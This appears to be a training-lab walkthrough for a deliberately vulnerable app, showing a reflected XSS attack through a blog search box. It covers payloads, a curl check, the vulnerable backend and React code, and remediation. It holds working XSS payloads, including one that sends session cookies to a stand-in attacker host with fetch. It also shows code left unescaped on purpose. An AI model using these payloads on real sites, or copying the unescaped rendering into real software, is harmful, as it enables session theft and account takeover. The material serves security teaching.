# Reflected XSS via Blog Search

## Objective

Perform a **Reflected Cross-Site Scripting (XSS)** attack through the blog search functionality to execute arbitrary JavaScript in a victim's browser.

## Prerequisites

- Access to the OCIGoat Module 1 blog application (authenticated or unauthenticated)
- A web browser with developer tools

## Steps

### 1. Navigate to the Blog Page

Open the OCIGoat blog application and navigate to the **Posts** page. Locate the search bar at the top of the posts listing.

### 2. Inject a Basic XSS Payload

In the search field, enter the following payload:

```
<img src='a' onerror=alert('xss')>
```

Press **Enter** or click the **Search** button.

### 3. Observe the Alert

A browser alert dialog appears with the text `xss`, confirming that JavaScript execution was achieved.

### 4. Inject an Advanced Payload (Cookie Stealing)

To demonstrate real-world impact, inject a payload that steals session cookies:

```
<img src='a' onerror=fetch('https://attacker.example.com/steal?c='+document.cookie)>
```

### 5. Verify via curl

```bash
curl -X POST "${API_GATEWAY_URL}/xss" \
  -H "Content-Type: application/json" \
  -d '{"search": "<img src=x onerror=alert(1)>"}'
```

**Expected Response:**

```json
{
  "query": "<img src=x onerror=alert(1)>",
  "results": [],
  "html": "<div>Search results for: <img src=x onerror=alert(1)></div>"
}
```

The `html` field contains the unsanitized payload, which the frontend renders via `dangerouslySetInnerHTML`.

## Expected Output

- Browser alert dialog confirming XSS execution
- Network request to attacker server with stolen cookies (advanced payload)
- curl response showing the raw HTML with the injected payload

## Explanation

### Why It Works

**Backend (OCI Function):** The `handle_xss` handler in `func.py` takes the user-supplied `search` parameter and embeds it directly into an HTML string without any escaping or sanitization:

```python
"html": f"<div>Search results for: {query}</div>"
```

This f-string interpolation means any HTML or JavaScript in the query is reflected verbatim in the response.

**Frontend (React):** The `Blog.js` component renders the search results using React's `dangerouslySetInnerHTML` prop:

```jsx
<div dangerouslySetInnerHTML={{ __html: searchResults }} />
```

This prop bypasses React's built-in XSS protection, which would otherwise escape HTML entities. The `searchResults` variable comes directly from the API response's `html` field.

### Attack Chain

```
User enters malicious search term
        │
        ▼
POST /xss → API Gateway → OCI Function (handle_xss)
        │
        ▼
Function returns { html: "<div>...unsanitized input...</div>" }
        │
        ▼
React renders via dangerouslySetInnerHTML
        │
        ▼
JavaScript executes in victim's browser
```

### OCI Context

The `/xss` endpoint is exposed through an OCI API Gateway with **no authentication**. The route configuration allows public access with permissive CORS (`allowed_origins: ["*"]`). The OCI Function itself does not validate or sanitize input before constructing the HTML response.

### Remediation

1. **Backend:** Sanitize the `query` parameter using HTML entity encoding before embedding in the response, or return structured data (no HTML) and let the frontend handle rendering.
2. **Frontend:** Never use `dangerouslySetInnerHTML`. Render search results as text content instead.
3. **API Gateway:** Add authentication and input validation policies at the gateway level.
